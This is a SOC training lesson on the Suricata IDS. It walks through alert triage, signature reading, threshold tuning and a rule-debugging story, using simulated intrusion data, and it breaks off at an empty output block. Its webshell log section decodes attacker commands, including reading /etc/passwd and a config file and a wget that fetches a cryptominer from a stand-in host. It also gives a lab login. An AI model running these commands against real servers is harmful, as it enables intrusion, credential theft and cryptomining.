# Lesson 06 - Suricata IDS: read, triage and write signatures

Zeek (lesson 05) describes traffic and leaves the judging to you. **Suricata** is an **IDS** (intrusion
detection system): it matches the same traffic against thousands of **signatures** and raises an
**alert** whenever one matches. In this lesson you work with an IDS the way a SOC does: read the alerts,
separate signal from noise, understand exactly why a signature fired, tune a noisy one, and write and
test your own.

## What you'll learn

- What Suricata writes (EVE JSON and `fast.log`) and how to read it in Splunk, KQL and PowerShell
- The difference between the lab's own rules and the free ET Open ruleset, and which alerts are verdicts
- How to read a Suricata rule keyword by keyword
- How to tame a noisy rule with a threshold, and what you lose by doing it
- Why a rule can be correct and still never fire (the SID 9000009 story)
- How to write your own rule, run it on the capture, and count its alerts

## Tools

- **Splunk** at http://localhost:8000 (user `admin`, password `SocLab!2026`), index `suricata`,
  macro `` `suricata_alerts` `` (alerts only)
- The **KQL console** at http://localhost:5000/kql, table `Suricata_CL`
- Suricata's files on disk: `data\out\network\suricata\eve.json` and `fast.log`
- The rules: `detections\suricata\lab.rules` (SIDs 9000001-9000009) plus **ET Open** (downloaded by the lab)
- **VS Code** to read and edit the rules, **git** to read their history

## Time

90-120 minutes.

## Before you start

1. **Start this lesson's services.** Open PowerShell, go to the lab folder and run:

   ```powershell
   cd C:\Users\omara\soc-lab
   .\lab lesson start 06
   ```

   This starts only what lesson 06 needs (Splunk, the Kusto engine and the KQL console) and stops the
   other services to save memory. It also prepares the data: the logs, the Zeek and Suricata output
   (Suricata run on the capture with the lab rules and ET Open), and the Splunk and Kusto loads. When it
   prints **Ready** with the URLs, you can begin.

2. **Check what is running.** In the same PowerShell window:

   ```powershell
   .\lab status
   ```

   Look for these lines (other lines may appear too). All three must say `Up`:

   ```
     soclab-kusto                     Up 11 hours
     soclab-soar                      Up About an hour
     soclab-splunk                    Up 11 hours (healthy)
   ```

3. **Splunk:** http://localhost:8000, log in, open **Search & Reporting**, and **set the time picker to
   `All time`** before your first search. Paste each SPL block into the search bar and press **Enter**.
   Results of `stats` and `table` appear on the **Statistics** tab.

4. **KQL:** http://localhost:5000/kql. Clear the box (Ctrl+A, Delete), paste, press **Ctrl+Enter**.

5. **PowerShell:** every PowerShell command in this lesson runs in `C:\Users\omara\soc-lab`. If you
   opened a new window, run `cd C:\Users\omara\soc-lab` first.

6. **How to read the outputs.** Outputs are text tables captured with `.\lab spl` and `.\lab kql`. Long
   values are cut and end with `...`. The terminal prints `_time` as `2026-12-09T09:31:46.115+00:00`;
   the Splunk page shows `2026-12-09 09:31:46.115`. All times are **UTC**. The scenario day is
   "yesterday" from when your lab data was generated; your date may differ from `2026-12-09`, but every
   time of day is the same.

## New words

| Word | Meaning |
|---|---|
| **IDS** | Intrusion Detection System: watches traffic and raises alerts. It does not block (an IPS would). |
| **Signature / rule** | A pattern Suricata looks for, for example "an HTTP POST to /api/v2/telemetry with an IE 8 user agent". |
| **SID / rev** | Signature ID (a unique number) and revision (bumped every time the rule changes). |
| **EVE JSON** | Suricata's main output file, `eve.json`: one JSON object per line. Each has an `event_type` (`alert`, `http`, `dns`, ...). |
| **fast.log** | One short human-readable line per alert. |
| **ET Open** | Emerging Threats Open, a free community ruleset with tens of thousands of rules. |
| **Sticky buffer** | A rule keyword such as `http.uri;` that says *where* the next `content` must match. |
| **`$HOME_NET` / `$EXTERNAL_NET`** | Rule variables: our network (10.0.0.0/8 and private ranges) and everything else. |
| **Severity** | In EVE, `alert.severity` **1 = high**, 2 = medium, 3 = low. It comes from the rule's `classtype`. |
| **Threshold** | A rule option that limits how often a rule alerts, or makes it alert only after N matches. |
| **False positive** | An alert on activity that is actually fine. |

---

### Step 1 - What is in EVE?

**The idea.** Suricata writes everything into **EVE JSON**: not only alerts, but also protocol events
(`http`, `dns`, `fileinfo`, `ssh`), much like Zeek's logs. Each line has an `event_type`. The lab
loaded EVE into Splunk (`index=suricata`) and Kusto (`Suricata_CL`). If the SIEM were down, you would
read the files on disk.

**What we're going to do.** Count events by type in Splunk, then count the alerts straight from the
file on disk and look at the first lines of `fast.log`.

**Do it.** In the Splunk search bar (time picker **All time**):

```spl
index=suricata | stats count by event_type | sort - count
```
<!-- expect: alert; 950; fileinfo; http -->

Then in PowerShell, in `C:\Users\omara\soc-lab`, the same alerts from disk (two commands, one per line):

```powershell
(Select-String -Path data\out\network\suricata\eve.json -Pattern '"event_type":"alert"').Count
Get-Content data\out\network\suricata\fast.log -TotalCount 5
```

**What you should see.** Splunk:

```
event_type  count
----------  -----
dns         2380
fileinfo    2146
http        1280
alert       950
ssh         439
```

PowerShell (long lines wrap in your window):

```
950
12/09/2026-01:10:04.018050  [**] [1:9000007:1] LAB Web vulnerability scanner (Nikto user-agent) [**] [Classification: access to a potentially vulnerable web application] [Priority: 2] {TCP} 198.51.100.200:53430 -> 10.10.30.5:80
12/09/2026-01:10:04.625424  [**] [1:2031502:3] ET INFO Request to Hidden Environment File - Inbound [**] [Classification: Misc activity] [Priority: 3] {TCP} 198.51.100.200:57026 -> 10.10.30.5:80
12/09/2026-01:10:06.074720  [**] [1:2002677:15] ET SCAN Nikto Web App Scan in Progress [**] [Classification: Web Application Attack] [Priority: 1] {TCP} 198.51.100.200:49740 -> 10.10.30.5:80
12/09/2026-01:10:10.940082  [**] [1:2101201:12] GPL WEB_SERVER 403 Forbidden [**] [Classification: Attempted Information Leak] [Priority: 2] {TCP} 10.10.30.5:80 -> 198.51.100.200:51367
12/09/2026-01:10:20.455957  [**] [1:2101201:12] GPL WEB_SERVER 403 Forbidden [**] [Classification: Attempted Information Leak] [Priority: 2] {TCP} 10.10.30.5:80 -> 198.51.100.200:60077
```

**What just happened.** About 2,380 DNS events, 2,146 file events, 1,280 HTTP events, **950 alerts** and
439 SSH events. (The lab drops Suricata's `flow` and `stats` events before loading the SIEMs.)
The file on disk gives the same **950** alerts.

Read a `fast.log` line left to right: time (`month/day/year-time`, UTC), `[1:SID:rev]`, the rule's
message, its classification, priority (1 = high), protocol, and `source IP:port -> destination IP:port`.
The day starts with a web scanner (198.51.100.200) hitting WEB-01 (10.10.30.5) at 01:10.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `index=suricata` | All Suricata events in Splunk. |
| `stats count by event_type \| sort - count` | Events per type, biggest first. |
| `Select-String -Path data\out\network\suricata\eve.json` | PowerShell's "grep": reads `eve.json` and finds lines that contain the pattern. |
| `-Pattern '"event_type":"alert"'` | The exact text every alert line in EVE contains. The outer single quotes keep the inner double quotes as normal text. |
| `(Select-String ...).Count` | The brackets run the search first; `.Count` is how many lines matched. |
| `Get-Content data\out\network\suricata\fast.log -TotalCount 5` | Prints the first 5 lines of `fast.log`. |

**How this leads to the next step.** 950 alerts is too many to read one by one. First split them by
where the rules came from: the lab's own rules or ET Open.

---

### Step 2 - Lab rules vs ET Open

**The idea.** Suricata here runs two rulesets. The **lab rules** (`detections\suricata\lab.rules`, SIDs
9000001-9000009) were written for this company's threats. **ET Open** is a free community ruleset that
knows nothing about this company. Lab SIDs start at 9000000, so the SID tells you the source.

**What we're going to do.** Count alerts and distinct signatures per ruleset in Splunk and KQL, then
list the nine lab rules and their alert counts.

**Do it.** In the Splunk search bar (All time):

```spl
`suricata_alerts`
| eval ruleset=if('alert.signature_id'>=9000000, "lab", "ET Open / built-in")
| stats count dc(alert.signature_id) AS signatures by ruleset
```
<!-- expect: lab; 896; ET Open -->

The same split in the KQL console:

```kql
Suricata_CL
| where event_type == "alert"
| summarize Alerts = count(), Signatures = dcount(alert_signature_id)
    by Ruleset = iff(alert_signature_id >= 9000000, "lab", "ET Open / built-in")
```
<!-- expect: lab; 896; 54 -->

Then, back in Splunk, the lab rules one by one:

```spl
`suricata_alerts` alert.signature_id>=9000000
| stats count by alert.signature_id alert.signature alert.severity
| sort alert.signature_id
```
<!-- expect: 9000001; 865; 9000009; LAB Large upload -->

**What you should see.** Splunk split:

```
ruleset             count  signatures
------------------  -----  ----------
ET Open / built-in  54     15
lab                 896    9
```

KQL split:

```
Ruleset             Alerts  Signatures
------------------  ------  ----------
lab                 896     9
ET Open / built-in  54      15
```

The lab rules:

```
alert.signature_id  alert.signature                                                         alert.severity  count
------------------  ----------------------------------------------------------------------  --------------  -----
9000001             LAB QuillBeacon C2 check-in (POST /api/v2/telemetry, legacy MSIE UA)    1               865
9000002             LAB Script or binary fetched over HTTP without User-Agent               2               2
9000003             LAB Windows PE executable downloaded over HTTP                          1               1
9000004             LAB Possible DNS tunnel - long base32 label                             2               3
9000005             LAB Internal host using a non-corporate DNS resolver                    1               1
9000006             LAB Webshell command passed in c= parameter                             1               10
9000007             LAB Web vulnerability scanner (Nikto user-agent)                        2               1
9000008             LAB Possible SSH brute force (30+ connections in 60s)                   1               12
9000009             LAB Large upload to the internet (>1 MB from client in one connection)  1               1
```

**What just happened.** **896 alerts from all 9 lab signatures**, and **54 alerts from 15 ET Open
signatures**: 950 in total. Every lab rule fired at least once. The lab's tests check exactly that
(`tests/test_network.py::test_every_lab_suricata_rule_fires`), because a rule that never fires looks the
same as a rule with nothing to find (Step 8 shows why that matters).

One rule makes almost all the noise: **9000001, the C2 check-in, 865 alerts**. Step 5 deals with that.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `` `suricata_alerts` `` | Macro: `index=suricata sourcetype="suricata:eve" event_type=alert`. |
| `eval ruleset=if(cond, "lab", "ET Open / built-in")` | Makes a new field: "lab" if the condition is true, else the other text. |
| `'alert.signature_id'>=9000000` | In `eval`/`where`, a field name with dots goes in single quotes. |
| `dc(alert.signature_id) AS signatures` | Distinct count of SIDs: how many different rules fired. |
| KQL `alert_signature_id` | The same field in Kusto: dots became underscores. |
| KQL `by Ruleset = iff(...)` | Group by a value computed on the fly. `iff` = KQL's if. |
| `alert.signature_id>=9000000` | In the base search (no quotes needed there): only lab SIDs. |
| `sort alert.signature_id` | Ascending by SID. |

**How this leads to the next step.** The 15 ET Open signatures are not all equally useful. Next, list
them and sort verdicts from context.

---

### Step 3 - The ET Open alerts: verdicts or context?

**The idea.** ET Open rule names start with a prefix that tells you the author's intent. `ET MALWARE`,
`ET EXPLOIT`, `ET SCAN` (and here `ET WEB_SERVER`) describe an attack directly: treat them as likely
**verdicts**. `ET INFO`, `ET POLICY` and `ET HUNTING` describe something *interesting*: treat them as
**context** or leads, not proof.

**What we're going to do.** List every ET Open signature that fired, with category, severity and count.

**Do it.** In the Splunk search bar (All time):

```spl
`suricata_alerts` alert.signature_id<9000000
| stats count by alert.signature_id alert.signature alert.category alert.severity
| sort - count
```
<!-- expect: ET SCAN LibSSH Based Frequent SSH Connections; ET INFO User-Agent (python-requests) Inbound to Webserver; ET SCAN Nikto Web App Scan in Progress -->

**What you should see.** 15 rows (category cut):

```
alert.signature_id  alert.signature                                                         alert.category                      alert.severity  count
------------------  ----------------------------------------------------------------------  ----------------------------------  --------------  -----
2006546             ET SCAN LibSSH Based Frequent SSH Connections Likely BruteForce Attack  Attempted Administrator Privileg...  1               13
2017515             ET INFO User-Agent (python-requests) Inbound to Webserver               Misc activity                       3               10
2001219             ET SCAN Potential SSH Scan                                              Attempted Information Leak          2               7
2101201             GPL WEB_SERVER 403 Forbidden                                            Attempted Information Leak          2               7
2038967             ET INFO SSH-2.0-Go version string Observed in Network Traffic           Misc activity                       3               6
2002677             ET SCAN Nikto Web App Scan in Progress                                  Web Application Attack              1               2
2009363             ET HUNTING Suspicious Chmod Usage in URI (Inbound)                      Attempted Administrator Privileg...  1               1
2014819             ET INFO Packed Executable Download                                      Misc activity                       3               1
2018959             ET INFO PE EXE or DLL Windows file download HTTP                        Potential Corporate Privacy Vio...  1               1
2031502             ET INFO Request to Hidden Environment File - Inbound                    Misc activity                       3               1
2032162             ET INFO PS1 Powershell File Request                                     Potentially Bad Traffic             2               1
2032170             ET HUNTING Generic Powershell DownloadFile Command                      Potentially Bad Traffic             2               1
2032172             ET HUNTING Generic Powershell Launching Hidden Window                   Potentially Bad Traffic             2               1
2049400             ET WEB_SERVER /etc/passwd Detected in URI                               Attempted Information Leak          2               1
2064542             ET HUNTING schtasks create Command in HTTP Body Response                Potentially Bad Traffic             2               1
```

**What just happened.**
- **Verdict-like:** the `SCAN` rules for the SSH brute force (LibSSH, 13) and the Nikto scan, and
  `ET WEB_SERVER /etc/passwd Detected in URI`. They describe the attack itself.
- **Context:** `INFO` and `HUNTING`. A PE download or a `python-requests` client is normal for many
  businesses. They become meaningful next to other evidence: for example the `HUNTING` PowerShell
  `DownloadFile`, hidden window and `schtasks create` hits all match inside the stager script that
  WS-FIN-07 downloaded at 09:31.

ET Open found pieces of the web, SSH and endpoint stories without knowing anything about this
company. And it **missed the C2 completely**: only the custom rule 9000001 caught the beacon. Community
rules plus your own rules beat either alone.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `alert.signature_id<9000000` | Everything that is not a lab rule. |
| `alert.signature` | The rule's message (`msg`). |
| `alert.category` | The rule's classtype, in words. |
| `alert.severity` | 1 = high, 2 = medium, 3 = low. |
| `sort - count` | Most frequent first. |

**How this leads to the next step.** To trust or tune a rule you must understand it. Open the busiest
lab rule, 9000001, and read it keyword by keyword.

---

### Step 4 - Read a signature: SID 9000001

**The idea.** A Suricata rule has a **header** and **options**:
`action protocol source_ip source_port -> destination_ip destination_port (option; option; ...)`.
Options that end in a buffer name, like `http.uri;`, are **sticky buffers**: every `content` after them
is matched inside that part of the traffic, until the next buffer.

**What we're going to do.** Open the lab rules in VS Code and read SID 9000001.

**Do it.** In PowerShell, in `C:\Users\omara\soc-lab`:

```powershell
code detections\suricata\lab.rules
```

In VS Code, find the line that contains `sid:9000001;` (Ctrl+F). Read it; don't change anything.

**What you should see.** One long line (shown here wrapped):

```
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB QuillBeacon C2 check-in (POST /api/v2/telemetry, legacy MSIE UA)";
  flow:established,to_server; http.method; content:"POST"; http.uri; content:"/api/v2/telemetry"; startswith;
  http.user_agent; content:"MSIE 8.0"; classtype:trojan-activity; sid:9000001; rev:1;
  metadata:mitre_technique_id T1071.001, mitre_tactic_name Command_And_Control;)
```

**What just happened.** The rule fires on a **POST** to a URI that **starts with** `/api/v2/telemetry`,
from inside to the internet, with a user agent containing **`MSIE 8.0`**.

Why both the URI and the user agent? The URI alone would hit any legitimate app with an
`/api/v2/telemetry` endpoint (many SaaS products have one). The user agent alone would hit an old kiosk or
scanner. Requiring **both** makes the rule precise.

**The command, piece by piece.** (Here, the rule.)

| Piece | What it does |
|---|---|
| `alert` | Action: raise an alert (other actions: `drop`, `pass`, ...). |
| `http` | Protocol: work on parsed HTTP transactions. |
| `$HOME_NET any -> $EXTERNAL_NET any` | From any port inside our network, to any port on the internet. |
| `msg:"..."` | The alert's text (`alert.signature` in EVE). |
| `flow:established,to_server` | Only on established TCP sessions, in the client-to-server direction. |
| `http.method; content:"POST"` | The method buffer must contain `POST`. |
| `http.uri; content:"/api/v2/telemetry"; startswith` | The URI must **begin** with the C2 path. |
| `http.user_agent; content:"MSIE 8.0"` | The user agent must contain `MSIE 8.0` (the hard-coded IE 8 string). |
| `classtype:trojan-activity` | The category. It sets the severity: 1 (high). |
| `sid:9000001; rev:1` | The rule's ID and version. |
| `metadata:mitre_technique_id T1071.001, ...` | Free-form tags: here the ATT&CK technique (Web Protocols C2), used by the lab's coverage map. |

**How this leads to the next step.** This precise rule still produced 865 alerts in Step 2. Precise is
not the same as quiet. Next, measure the noise and tune it.

---

### Step 5 - Alert fatigue: tune SID 9000001

**The idea.** **Alert fatigue** is what happens when analysts see the same alert hundreds of times: they
stop reading. A **threshold** of `type limit` lets a rule alert at most N times per time window for each
source (or destination). Alerts are for people; the full detail stays in the protocol logs.

**What we're going to do.** Measure how often 9000001 fired, between which hosts and over what time,
then write a tuned version that alerts at most once per hour per source.

**Do it.** In the Splunk search bar (All time):

```spl
`suricata_alerts` alert.signature_id=9000001
| stats count min(_time) AS first max(_time) AS last by src_ip dest_ip
| eval first=strftime(first, "%H:%M:%S"), last=strftime(last, "%H:%M:%S")
```
<!-- expect: 10.10.20.57; 203.0.113.66; 865 -->

**What you should see.**

```
src_ip       dest_ip       count  first     last
-----------  ------------  -----  --------  --------
10.10.20.57  203.0.113.66  865    09:32:05  23:58:13
```

**What just happened.** **865 alerts, 10.10.20.57 -> 203.0.113.66, from 09:32:05 to 23:58:13**: one alert
per beacon, all day. After the first one, the other 864 tell the analyst nothing new.

The tuned rule (the change is the `threshold` option and `rev:2`; it must stay on **one line** in a rules
file):

```
alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB QuillBeacon C2 check-in (POST /api/v2/telemetry, legacy MSIE UA)"; flow:established,to_server; http.method; content:"POST"; http.uri; content:"/api/v2/telemetry"; startswith; http.user_agent; content:"MSIE 8.0"; threshold:type limit, track by_src, count 1, seconds 3600; classtype:trojan-activity; sid:9000001; rev:2; metadata:mitre_technique_id T1071.001, mitre_tactic_name Command_And_Control;)
```

Always bump `rev` when you change a rule, so everyone can tell which version raised an alert.

**What you lose:** the per-beacon timing in the alert stream. You could no longer measure the 60-second
beacon from alerts alone. But Zeek's `conn.log` and Suricata's own `http` events still record every
request. **Alerts are for people; protocol logs are for investigation.** (You don't need to apply this
change; Step 9 has you edit the rules file for real.)

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `alert.signature_id=9000001` | Only this rule's alerts. |
| `stats count min(_time) AS first max(_time) AS last by src_ip dest_ip` | Per source/destination pair: number of alerts, first and last time. |
| `strftime(first, "%H:%M:%S")` | Formats a time as hours:minutes:seconds. |
| Rule: `threshold:type limit` | Alert at most `count` times per window. |
| Rule: `track by_src` | Count separately for each source IP. |
| Rule: `count 1, seconds 3600` | At most 1 alert per 3,600 seconds (1 hour). |
| Rule: `rev:2` | New revision number. |

**How this leads to the next step.** Some alerts are noisy, others come in pairs that belong together.
Next, two alerts from one TCP connection.

---

### Step 6 - One connection, two alerts

**The idea.** One TCP connection can raise several alerts: one rule may match the **request**, another the
**response**. Suricata gives every connection a **`flow_id`**; alerts with the same `flow_id` come from
the same connection (like Zeek's `uid`). The `file.data` buffer looks at the body of an HTTP response.

**What we're going to do.** Show the alerts for SIDs 9000002 and 9000003, then the 9000003 alert in KQL.

**Do it.** In the Splunk search bar (All time):

```spl
`suricata_alerts` (alert.signature_id=9000002 OR alert.signature_id=9000003)
| table _time src_ip src_port dest_ip dest_port alert.signature flow_id app_proto
```
<!-- expect: LAB Script or binary fetched over HTTP without User-Agent; LAB Windows PE executable downloaded over HTTP; 51561 -->

Then in the KQL console:

```kql
Suricata_CL
| where event_type == "alert" and alert_signature_id == 9000003
| project TimeGenerated, src_ip, dest_ip, http_hostname, http_url, alert_signature
```
<!-- expect: /dl/msteamsupd.exe; files.dropzone-share.test -->

**What you should see.** Splunk (app_proto column dropped to fit):

```
_time                          src_ip        src_port  dest_ip       dest_port  alert.signature                                            flow_id
-----------------------------  ------------  --------  ------------  ---------  ---------------------------------------------------------  ----------------
2026-12-09T09:31:46.115+00:00  203.0.113.80  80        10.10.20.57   51561      LAB Windows PE executable downloaded over HTTP             562951652960879
2026-12-09T09:31:46.114+00:00  10.10.20.57   51561     203.0.113.80  80         LAB Script or binary fetched over HTTP without User-Agent  562951652960879
2026-12-09T09:31:43.294+00:00  10.10.20.57   51558     203.0.113.80  80         LAB Script or binary fetched over HTTP without User-Agent  1984896700155258
```

All three have `app_proto` = `http`. Your `flow_id` numbers may differ if Suricata was re-run; what
matters is that two of them are equal.

KQL:

```
TimeGenerated                src_ip        dest_ip      http_hostname              http_url            alert_signature
---------------------------  ------------  -----------  -------------------------  ------------------  ----------------------------------------------
2026-12-09T09:31:46.115986Z  203.0.113.80  10.10.20.57  files.dropzone-share.test  /dl/msteamsupd.exe  LAB Windows PE executable downloaded over HTTP
```

**What just happened.** Two 9000002 alerts (`/a.ps1` at 09:31:43 and `/dl/msteamsupd.exe` at 09:31:46)
and one 9000003. The **09:31:46 pair shares the same `flow_id`** (and the same ports, 51561 <-> 80): one TCP
connection.
- **9000002** matched the **request**: a `GET` for a `.exe` URI with no `User-Agent` header.
- **9000003** matched the **response**: the body starts with `MZ` and contains "This program cannot be run
  in DOS mode", the header of every Windows executable. That is why its source is the server.

The server sent the executable **gzip-compressed**, yet 9000003 matched. `file.data` inspects the body
**after** HTTP decompression, so compression does not hide a PE file from Suricata.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `(alert.signature_id=9000002 OR alert.signature_id=9000003)` | Either rule. Brackets group the `OR`. |
| `src_port`, `dest_port` | Ports. The client port (51561) is random; the server port is 80. |
| `flow_id` | Suricata's ID for the connection. Same value = same connection. |
| `app_proto` | The application protocol Suricata detected (`http`). |
| KQL `alert_signature_id == 9000003` | The PE download rule. |
| `http_hostname`, `http_url` | The HTTP Host and URL of the transaction that triggered the alert. |

**How this leads to the next step.** So far the alerts were about WS-FIN-07. Many alerts point the other
way: at the public web server.

---

### Step 7 - The web server under attack

**The idea.** WEB-01 (10.10.30.5) faces the internet, so it gets scanned and attacked. Alerts tell you
*that* something happened. Suricata's own `http` events (not alerts) tell you *exactly what* each client
asked for, so you can rebuild an attacker's actions in order.

**What we're going to do.** List every alert against WEB-01 by signature and source, then list every HTTP
request 198.51.100.23 made.

**Do it.** In the Splunk search bar (All time):

```spl
`suricata_alerts` dest_ip="10.10.30.5" | stats count by alert.signature src_ip | sort - count
```
<!-- expect: 198.51.100.23; LAB Webshell command passed in c= parameter; 198.51.100.200 -->

Then the requests from the top attacker:

```spl
index=suricata event_type=http src_ip="198.51.100.23"
| table _time http.http_method http.url http.status http.http_user_agent
| sort _time
```
<!-- expect: /uploads/img.php?c=id; python-requests/2.31.0; xmrig -->

**What you should see.** Alerts (19 rows, trimmed):

```
alert.signature                                                         src_ip          count
----------------------------------------------------------------------  --------------  -----
ET SCAN LibSSH Based Frequent SSH Connections Likely BruteForce Attack  198.51.100.23   13
LAB Possible SSH brute force (30+ connections in 60s)                   198.51.100.23   12
ET INFO User-Agent (python-requests) Inbound to Webserver               198.51.100.23   10
LAB Webshell command passed in c= parameter                             198.51.100.23   10
ET SCAN Potential SSH Scan                                              198.51.100.23   4
ET SCAN Nikto Web App Scan in Progress                                  198.51.100.200  2
ET HUNTING Suspicious Chmod Usage in URI (Inbound)                      198.51.100.23   1
ET INFO Request to Hidden Environment File - Inbound                    198.51.100.200  1
ET INFO SSH-2.0-Go version string Observed in Network Traffic           103.236.98.21   1
...
ET WEB_SERVER /etc/passwd Detected in URI                               198.51.100.23   1
LAB Web vulnerability scanner (Nikto user-agent)                        198.51.100.200  1
```

Requests (10 rows; method `GET`, status `200` and user agent `python-requests/2.31.0` on every row):

```
_time                          http.url
-----------------------------  ------------------------------------------------------------------------
2026-12-09T02:15:09.025+00:00  /uploads/img.php?c=id
2026-12-09T02:17:23.534+00:00  /uploads/img.php?c=uname%20-a
2026-12-09T02:18:31.476+00:00  /uploads/img.php?c=cat%20/etc/passwd
2026-12-09T02:20:39.467+00:00  /uploads/img.php?c=ls%20-la%20/var/www/html
2026-12-09T02:21:54.744+00:00  /uploads/img.php?c=cat%20/var/www/html/config.php
2026-12-09T02:23:10.343+00:00  /uploads/img.php?c=ps%20aux
2026-12-09T02:24:00.646+00:00  /uploads/img.php?c=netstat%20-antp
2026-12-09T02:26:10.866+00:00  /uploads/img.php?c=wget%20-q%20http%3A//203.0.113.80/xmrig%20-O%20/tmp/.x
2026-12-09T02:28:16.193+00:00  /uploads/img.php?c=chmod%20%2Bx%20/tmp/.x
2026-12-09T02:30:00.178+00:00  /uploads/img.php?c=crontab%20-l
```

**What just happened.** Two attackers:
- **198.51.100.200** ran **Nikto** at 01:10 (ET SCAN Nikto + the lab's 9000007): noisy, harmless.
- **198.51.100.23** brute-forced SSH at about 02:00 (ET SCAN LibSSH, 9000008), then from **02:15** used
  `python-requests` against a webshell, `/uploads/img.php`, passing commands in `c=`.

Decoded (`%20` is a space), the commands in order are:
`id` -> `uname -a` -> `cat /etc/passwd` -> `ls -la /var/www/html` -> `cat /var/www/html/config.php` ->
`ps aux` -> `netstat -antp` -> `wget -q http://203.0.113.80/xmrig -O /tmp/.x` -> `chmod +x /tmp/.x` ->
`crontab -l`.

That is recon, credential hunting (`config.php` usually holds the database password), then downloading a
**cryptominer** (`xmrig`) and preparing persistence via cron. Note **203.0.113.80** again: the same
server that hosted the Windows stager. Two incidents, one shared piece of infrastructure.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `dest_ip="10.10.30.5"` | Alerts whose destination is WEB-01. |
| `stats count by alert.signature src_ip` | Alerts per rule per attacker. |
| `index=suricata event_type=http` | Suricata's HTTP protocol events (every request, alert or not). |
| `src_ip="198.51.100.23"` | Only this client. |
| `http.http_method http.url http.status http.http_user_agent` | Method, URL with query string, status code, user agent. |
| `sort _time` | Oldest first, so you read the attack in order. |

**How this leads to the next step.** WEB-01 was the target. Were other important servers targeted too?
A watchlist join in KQL answers that for all of them at once.

---

### Step 8 - High-value assets in KQL

**The idea.** Joining alerts with the `HighValueAssets` watchlist turns "an alert" into "an alert
against something we care about". The watchlist holds DC01, SRV-FILE-01, WS-IT-01 and WEB-01 with their
IPs and a `Criticality`.

**What we're going to do.** Join `Suricata_CL` alerts with the watchlist on the destination IP and
summarize by asset and attacker.

**Do it.** In the KQL console:

```kql
let hva = _GetWatchlist('HighValueAssets') | project IPAddress, Hostname, Criticality;
Suricata_CL
| where event_type == "alert"
| join kind=inner hva on $left.dest_ip == $right.IPAddress
| summarize Alerts = count(), Signatures = make_set(alert_signature) by Hostname, Criticality, src_ip
| order by Alerts desc
```
<!-- expect: WEB-01; 198.51.100.23; 198.51.100.200 -->

**What you should see.** `8 row(s)` (signature lists cut):

```
Hostname  Criticality  src_ip          Alerts  Signatures
--------  -----------  --------------  ------  ---------------------------------------------------------------
WEB-01    high         198.51.100.23   51      ["ET SCAN Potential SSH Scan","ET SCAN LibSSH Based Frequent ...
WEB-01    high         198.51.100.200  4       ["LAB Web vulnerability scanner (Nikto user-agent)","ET INFO ...
WEB-01    high         103.236.98.21   2       ["ET INFO SSH-2.0-Go version string Observed in Network Traff...
WEB-01    high         45.99.24.156    2       ["ET INFO SSH-2.0-Go version string Observed in Network Traff...
WEB-01    high         61.177.53.159   2       ["ET INFO SSH-2.0-Go version string Observed in Network Traff...
WEB-01    high         185.213.25.232  1       ["ET INFO SSH-2.0-Go version string Observed in Network Traffic"]
WEB-01    high         141.188.208.49  1       ["ET INFO SSH-2.0-Go version string Observed in Network Traffic"]
WEB-01    high         61.206.52.30    1       ["ET INFO SSH-2.0-Go version string Observed in Network Traffic"]
```

**What just happened.** Only **WEB-01 (high)** is ever the destination of an alert:
**198.51.100.23** (51 alerts: SSH brute force, webshell, python-requests, chmod), **198.51.100.200**
(Nikto, 4) and a few internet SSH scanners (`SSH-2.0-Go`, 1-2 alerts each).

The internal servers (DC01, SRV-FILE-01) never appear as **destinations**. Their attacks came from inside
(lateral movement over SMB) or went **out** (the DNS tunnel), which perimeter-style rules do not cover.
An empty result for an asset does not mean it is safe; it may mean your rules don't look that way.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `let hva = _GetWatchlist('HighValueAssets') \| project ...` | The watchlist, three columns, saved as `hva`. |
| `where event_type == "alert"` | `Suricata_CL` also holds http/dns/tls/fileinfo events; keep alerts. |
| `join kind=inner hva on $left.dest_ip == $right.IPAddress` | Keep alerts whose destination IP is in the watchlist. |
| `make_set(alert_signature)` | The list of distinct rule names per group. |
| `by Hostname, Criticality, src_ip` | One row per asset and attacker. |

**How this leads to the next step.** Every lab rule fired. But one of them, 9000009, did not always.
Its history holds the most useful lesson about IDS rules.

---

### Step 9 - The rule that never fired (SID 9000009)

**The idea.** SID 9000009 flags uploads over 1 MB. Its first version looked right and **never matched**.
Why: Suricata evaluates an `http` rule when it has parsed the **request line and headers**. At that moment
the client has sent a few hundred bytes. A byte-count condition (`stream_size`) checked then is false,
and the rule is not checked again for that request. A `tcp` rule, by contrast, is evaluated on every
packet of the stream.

**What we're going to do.** Read the rule's history with git, then confirm the fixed rule fires, from the
file on disk and in Splunk.

**Do it.** In PowerShell, in `C:\Users\omara\soc-lab` (the `Select-String` keeps only the interesting lines;
without it, `git log -p -- detections/suricata/lab.rules` shows everything and you press `q` to leave the
pager):

```powershell
git log -p -- detections/suricata/lab.rules | Select-String -Pattern "^commit|^Date|^[-+]alert.*9000009"
```

Then the alert in `fast.log`:

```powershell
Select-String -Path data\out\network\suricata\fast.log -Pattern ':9000009:' | ForEach-Object Line
```

Then in the Splunk search bar (All time):

```spl
`suricata_alerts` alert.signature_id=9000009 | table _time src_ip dest_ip dest_port alert.signature
```
<!-- expect: 10.10.20.57; 203.0.113.66; Large upload -->

**What you should see.** git (long lines wrap in your window; read the `-` and `+` lines):

```
commit 44b9e6c9cdd42f0412c970cef4ae6aaa1289f19c
Date:   Thu Dec 10 05:32:47 2026 +0400
-alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB Large HTTP POST to the internet (>1 MB)"; flow:established,to_server; http.method; content:"POST"; stream_size:client,>,1000000; threshold:type limit, track by_src, count 1, seconds 3600; classtype:policy-violation; sid:9000009; rev:1; ...)
+alert tcp $HOME_NET any -> $EXTERNAL_NET [80,8080,443] (msg:"LAB Large upload to the internet (>1 MB from client in one connection)"; flow:established,to_server; stream_size:client,>,1000000; threshold:type limit, track by_src, count 1, seconds 3600; classtype:policy-violation; sid:9000009; rev:2; ...)
commit 7426bb728c6e84e274f0d21b44b5e5db817f8250
Date:   Thu Dec 10 04:19:33 2026 +0400
+alert http $HOME_NET any -> $EXTERNAL_NET any (msg:"LAB Large HTTP POST to the internet (>1 MB)"; ... sid:9000009; rev:1; ...)
```

fast.log:

```
